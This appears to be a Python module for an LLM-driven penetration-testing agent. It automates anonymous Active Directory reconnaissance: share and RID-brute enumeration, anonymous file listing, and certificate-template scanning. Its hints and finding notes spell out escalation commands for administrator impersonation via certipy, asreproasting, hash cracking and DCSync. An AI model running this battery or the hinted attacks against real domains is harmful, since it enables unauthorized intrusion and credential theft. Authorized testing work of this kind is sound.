"""ad_anonymous_enum_cascade — exhaustive AD anonymous recon in one call.

Runs the canonical AD-DC anonymous probe battery so the LLM doesn't have
to grind through 20-50 individual tool calls trying every variant:

  1. nxc smb <target> -u '' -p '' --shares          → readable share list
  2. nxc smb <target> -u '' -p '' --rid-brute 10000 → user accounts via SAMR
  3. smbclient -N -L //<target>                      → share list (fallback)
  4. For each anonymous-readable non-default share:
     smbclient -N //<target>/<share> -c 'recurse;ls' → file inventory
  5. certipy find -u 'anonymous@<domain>' -p '' -dc-ip <ip> -stdout
                                                     → cert templates + ESC#

Writes findings for actionable discoveries (readable share with content,
ESC# vulnerable template). Returns a structured report listing every
discovery so the LLM can pivot to the next phase (share read, asreproast
with the user list, certipy req against the vuln template, etc).
"""
import re
import shlex
from typing import Any

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import CommandEvidence, Finding

# Shares that are always present on a Windows DC and not interesting per se.
_DEFAULT_SHARES = {"ADMIN$", "C$", "IPC$", "PRINT$", "NETLOGON", "SYSVOL", "FAX$"}

# Regex anchors. nxc emits a 4-column prefix per line; capture the trailing payload.
_NXC_PREFIX = re.compile(r"^SMB\s+\S+\s+\d+\s+\S+\s+")


def _strip_nxc_prefix(line: str) -> str:
    return _NXC_PREFIX.sub("", line.rstrip())


def _parse_nxc_shares(stdout: str) -> list[dict[str, Any]]:
    """Extract share name + readability flag from `nxc smb ... --shares` output.

    nxc prints a tabular block:
        Share  Permissions  Remark
        IPC$   READ         Remote IPC
        ...
    Readable shares have a non-empty permissions column.
    """
    shares: list[dict[str, Any]] = []
    in_table = False
    for raw in stdout.splitlines():
        payload = _strip_nxc_prefix(raw)
        if payload.startswith("Share") and "Permissions" in payload:
            in_table = True
            continue
        if payload.startswith("---"):
            continue
        if not in_table or not payload.strip():
            continue
        # Parse the row: name [whitespace] permissions [whitespace] remark
        parts = payload.split(None, 2)
        if not parts or parts[0] in {"Enumerated", "shares", "[*]", "[+]"}:
            continue
        name = parts[0]
        # Skip lines that don't look like share rows
        if not re.match(r"^[A-Za-z0-9$_\-]+$", name):
            continue
        # Detect READ permission token in remainder
        rest = " ".join(parts[1:]).upper()
        readable = "READ" in rest.split()  # whole token, not substring
        shares.append({"name": name, "readable": readable})
    return shares


def _parse_nxc_rid_brute(stdout: str) -> list[dict[str, Any]]:
    """Extract user accounts from `nxc smb ... --rid-brute` output.

    Lines look like:
        SMB  10.x  445  DC01  500: LOGGING\\Administrator (SidTypeUser)
    We keep only SidTypeUser, strip the domain prefix, and return rid+name.
    """
    users: list[dict[str, Any]] = []
    rid_re = re.compile(r"^(\d+):\s+(.+?)\s+\(SidTypeUser\)\s*$")
    for raw in stdout.splitlines():
        payload = _strip_nxc_prefix(raw)
        m = rid_re.match(payload)
        if not m:
            continue
        rid = int(m.group(1))
        full = m.group(2)
        name = full.split("\\", 1)[1] if "\\" in full else full
        users.append({"rid": rid, "name": name, "full": full})
    return users


def _parse_smbclient_list(stdout: str) -> list[str]:
    """Extract share names from `smbclient -N -L //<target>` output.

    Format (every row is tab/space-indented; junk fallback lines are not):
        \tSharename       Type      Comment
        \t---------       ----      -------
        \tIPC$            IPC       Remote IPC
        Reconnecting with SMB1 for workgroup listing.       ← junk, NOT indented
    """
    shares: list[str] = []
    in_table = False
    for raw in stdout.splitlines():
        line = raw.rstrip()
        stripped = line.lstrip()
        if stripped.startswith("Sharename"):
            in_table = True
            continue
        if stripped.startswith("---"):
            continue
        if not in_table:
            continue
        # Share rows are always whitespace-indented. SMB1-fallback messages
        # ("Reconnecting...", "Unable...") begin at column 0 — drop them and
        # end the table.
        if line == stripped:
            in_table = False
            continue
        if not stripped:
            in_table = False
            continue
        parts = stripped.split()
        if not parts:
            continue
        name = parts[0]
        if re.match(r"^[A-Za-z0-9$_\-]+$", name):
            shares.append(name)
    return shares


def _parse_smbclient_share_listing(stdout: str) -> list[dict[str, Any]]:
    """Extract regular-file entries from `smbclient -c 'recurse;ls'` output.

    Each file line has the smb tab-indented format:
        name                                A     1024  date
    where the second column flag is A/D/R/S/H. We keep A-flagged (archive
    = normal file) entries and skip directory placeholders (. and ..).
    """
    files: list[dict[str, Any]] = []
    file_re = re.compile(r"^\s*(\S.+?)\s+([ADRSH]+)\s+(\d+)\s+\w{3}\s+\w{3}\s+\d{1,2}")
    for raw in stdout.splitlines():
        m = file_re.match(raw)
        if not m:
            continue
        name = m.group(1).strip()
        flags = m.group(2)
        size = int(m.group(3))
        if name in {".", ".."}:
            continue
        if "D" in flags and "A" not in flags:
            continue  # pure directory
        files.append({"name": name, "size": size, "flags": flags})
    return files


def _parse_certipy_find_output(stdout: str) -> list[dict[str, Any]]:
    """Extract ESC# vulnerabilities from `certipy find -stdout` output.

    certipy reports each vulnerable template with a section like:

        Template Name : ...
        Certificate Authorities : ...
        [!] Vulnerabilities
          ESC1 : 'Authenticated Users' can enroll, ...
    """
    findings: list[dict[str, Any]] = []
    current_template: str | None = None
    current_ca: str | None = None
    in_vuln_section = False
    esc_re = re.compile(r"^\s*(ESC\d+)\s*[:=]\s*(.+)$")

    for raw in stdout.splitlines():
        line = raw.rstrip()
        stripped = line.lstrip()
        if "Template Name" in stripped and ":" in stripped:
            current_template = stripped.split(":", 1)[1].strip()
            in_vuln_section = False
            continue
        if "Certificate Authorities" in stripped and ":" in stripped:
            current_ca = stripped.split(":", 1)[1].strip()
            continue
        if "Vulnerabilities" in stripped:
            in_vuln_section = True
            continue
        if not in_vuln_section:
            continue
        m = esc_re.match(stripped)
        if not m:
            continue
        findings.append({
            "template": current_template or "?",
            "ca": current_ca or "?",
            "esc": m.group(1),
            "details": m.group(2).strip(),
        })
    return findings


def _build_report(
    *,
    shares: list[dict[str, Any]],
    users: list[dict[str, Any]],
    share_contents: dict[str, list[dict[str, Any]]],
    cert_findings: list[dict[str, Any]],
) -> tuple[str, str]:
    """Compose the human-readable summary + next_hint pointer."""
    readable_shares = [s for s in shares if s["readable"] and s["name"] not in _DEFAULT_SHARES]
    lines: list[str] = []
    lines.append(f"Shares discovered: {len(shares)} (readable non-default: {len(readable_shares)})")
    for s in readable_shares:
        contents = share_contents.get(s["name"], [])
        lines.append(f"  - {s['name']}: {len(contents)} file(s) listable")
        for f in contents[:5]:
            lines.append(f"      * {f['name']} ({f['size']} B)")
    lines.append(f"Users enumerated via RID brute: {len(users)}")
    for u in users[:10]:
        lines.append(f"  - {u['name']} (rid={u['rid']})")
    if len(users) > 10:
        lines.append(f"  ... and {len(users) - 10} more")
    lines.append(f"Cert template vulnerabilities: {len(cert_findings)}")
    for cf in cert_findings:
        lines.append(f"  - {cf['esc']} on '{cf['template']}' (CA: {cf['ca']})")

    # Pick the most actionable hint
    if cert_findings:
        cf = cert_findings[0]
        hint = (
            f"Try `certipy req -u <valid-user>@<dom> -p '<password>' "
            f"-ca '{cf['ca']}' -template '{cf['template']}' -upn administrator@<dom> "
            f"-dc-ip <ip>` then `certipy auth -pfx administrator.pfx -dc-ip <ip>`. "
            f"Need a valid user first — use the asreproast/RID-brute users to find one."
        )
    elif readable_shares:
        s = readable_shares[0]
        hint = (
            f"Read content of share '{s['name']}' for credential leaks: "
            f"`smbclient -N //<target>/{s['name']} -c 'recurse;ls;get <file>'`. "
            f"Look for .ps1/.bat/.config/.xml files with embedded passwords."
        )
    elif users:
        hint = (
            f"You have {len(users)} usernames. Try asreproast: "
            f"`impacket-GetNPUsers <dom>/ -no-pass -usersfile users.txt -dc-ip <ip>`. "
            f"Crack any AS-REP hashes with hashcat mode 18200."
        )
    else:
        hint = (
            "Anonymous enum yielded no actionable leads. Pivot to WSUS endpoints, "
            "DNS / SRV records, or web app fuzzing."
        )
    return "\n".join(lines), hint


@register_step(
    name="ad_anonymous_enum_cascade",
    description=(
        "Exhaustive AD anonymous recon battery in one call: nxc smb --shares + "
        "--rid-brute, smbclient -N -L, recurse-ls every anonymously-readable "
        "non-default share, certipy find anonymous. Writes findings for "
        "readable shares with file content + ESC# vulnerable cert templates. "
        "Returns a structured summary listing every discovery + next_hint "
        "pointing at the most actionable lead. Use this AS THE FIRST AD STEP "
        "after fingerprinting a Windows DC. Args: target (ip), domain (e.g. "
        "logging.htb)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string", "description": "DC IP address"},
            "domain": {"type": "string", "description": "AD domain FQDN"},
        },
        "required": ["target"],
    },
    default_timeout_s=300,
)
def step_ad_anonymous_enum_cascade(ctx: StepContext) -> StepResult:
    target = str(ctx.args.get("target", "")).strip()
    domain = str(ctx.args.get("domain", "")).strip()
    if not target:
        return StepResult(passed=False, message="target (DC IP) required")

    q_target = shlex.quote(target)
    q_dom = shlex.quote(domain) if domain else ""

    # M1 — nxc shares + permissions
    nxc_shares_cmd = f"nxc smb {q_target} -u '' -p '' --shares 2>&1"
    nxc_shares_out = ctx.exec(nxc_shares_cmd, timeout=60).stdout or ""
    shares = _parse_nxc_shares(nxc_shares_out)

    # M2 — fallback to smbclient -L if nxc gave nothing
    if not shares:
        smb_list_cmd = f"smbclient -N -L //{q_target} 2>&1"
        smb_list_out = ctx.exec(smb_list_cmd, timeout=30).stdout or ""
        smb_share_names = _parse_smbclient_list(smb_list_out)
        # Without nxc, we can't know permissions — assume non-default = worth probing
        shares = [
            {"name": n, "readable": n not in _DEFAULT_SHARES or n == "IPC$"}
            for n in smb_share_names
        ]

    # M3 — RID brute via nxc for user enumeration
    nxc_rid_cmd = f"nxc smb {q_target} -u '' -p '' --rid-brute 10000 2>&1"
    nxc_rid_out = ctx.exec(nxc_rid_cmd, timeout=120).stdout or ""
    users = _parse_nxc_rid_brute(nxc_rid_out)

    # M4 — recurse-ls every anonymously-readable non-default share
    share_contents: dict[str, list[dict[str, Any]]] = {}
    for s in shares:
        if not s["readable"] or s["name"] in _DEFAULT_SHARES:
            continue
        q_share = shlex.quote(s["name"])
        cmd = f"smbclient -N //{q_target}/{q_share} -c 'recurse;ls' 2>&1"
        out = ctx.exec(cmd, timeout=45).stdout or ""
        share_contents[s["name"]] = _parse_smbclient_share_listing(out)

    # M5 — certipy find anonymous (only useful if we have a domain)
    cert_findings: list[dict[str, Any]] = []
    if domain:
        cert_cmd = (
            f"certipy find -u 'anonymous@{q_dom}' -p '' "
            f"-dc-ip {q_target} -stdout 2>&1"
        )
        cert_out = ctx.exec(cert_cmd, timeout=60).stdout or ""
        cert_findings = _parse_certipy_find_output(cert_out)

    # Write findings for actionable discoveries
    finding_id: str | None = None
    readable_shares_with_content = [
        s for s in shares
        if s["readable"] and s["name"] not in _DEFAULT_SHARES
        and share_contents.get(s["name"])
    ]

    for s in readable_shares_with_content:
        fid = ctx.vault.next_finding_id()
        finding_id = finding_id or fid
        sample_files = ", ".join(
            f["name"] for f in share_contents[s["name"]][:3]
        )
        finding = Finding(
            id=fid,
            title=f"Anonymous SMB share '{s['name']}' allows file enumeration",
            host=target, port=445,
            cvss=5.3, cwe="CWE-200",
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
            status="confirmed",
            evidence=[CommandEvidence(
                cmd=f"smbclient -N //{target}/{s['name']} -c 'recurse;ls'",
                output_excerpt=f"listed {len(share_contents[s['name']])} files: {sample_files}",
            )],
        )
        ctx.vault.write_note(
            path=f"findings/{fid}-anonymous-share-{s['name'].lower()}.md",
            model=finding,
            body=(
                f"# {finding.title}\n\n"
                f"Anonymous SMB read access on `{s['name']}` listed "
                f"{len(share_contents[s['name']])} entries. Sample files:\n\n"
                + "\n".join(f"- `{f['name']}` ({f['size']} B)"
                            for f in share_contents[s['name']][:10])
                + "\n\nNext step: download interesting files for credential leak analysis.\n"
            ),
        )

    for cf in cert_findings:
        fid = ctx.vault.next_finding_id()
        finding_id = finding_id or fid
        finding = Finding(
            id=fid,
            title=f"ADCS {cf['esc']} on template '{cf['template']}'",
            host=target, port=445,
            cvss=8.8, cwe="CWE-285",
            cvss_vector="AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
            status="candidate",
            evidence=[CommandEvidence(
                cmd=f"certipy find -u anonymous@{domain} -p '' -dc-ip {target}",
                output_excerpt=f"{cf['esc']}: {cf['details']}",
            )],
        )
        esc_slug = cf["esc"].lower()
        tpl_slug = re.sub(r"[^a-z0-9]+", "-", cf["template"].lower()).strip("-")
        ctx.vault.write_note(
            path=f"findings/{fid}-{esc_slug}-{tpl_slug}.md",
            model=finding,
            body=(
                f"# {finding.title}\n\n"
                f"CA: `{cf['ca']}`\nTemplate: `{cf['template']}`\n\n"
                f"Vulnerability: {cf['details']}\n\n"
                f"Exploitation: with valid AD creds, "
                f"`certipy req -u <user>@{domain} -p <pass> -ca {cf['ca']} "
                f"-template '{cf['template']}' -upn administrator@{domain} "
                f"-dc-ip {target}` then PKINIT auth → DCSync.\n"
            ),
        )

    message, hint = _build_report(
        shares=shares, users=users,
        share_contents=share_contents, cert_findings=cert_findings,
    )

    # Empty everything → graceful degradation (tools missing or DC locked down)
    if not shares and not users and not cert_findings:
        return StepResult(
            passed=False,
            message=(
                "AD anon enum cascade ran but yielded no signals — sandbox "
                "tools (nxc/smbclient/certipy) may be missing or the DC has "
                "anonymous access fully locked down. Diagnostic: " + message
            ),
            next_hint=hint,
        )

    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=message,
        next_hint=hint,
    )
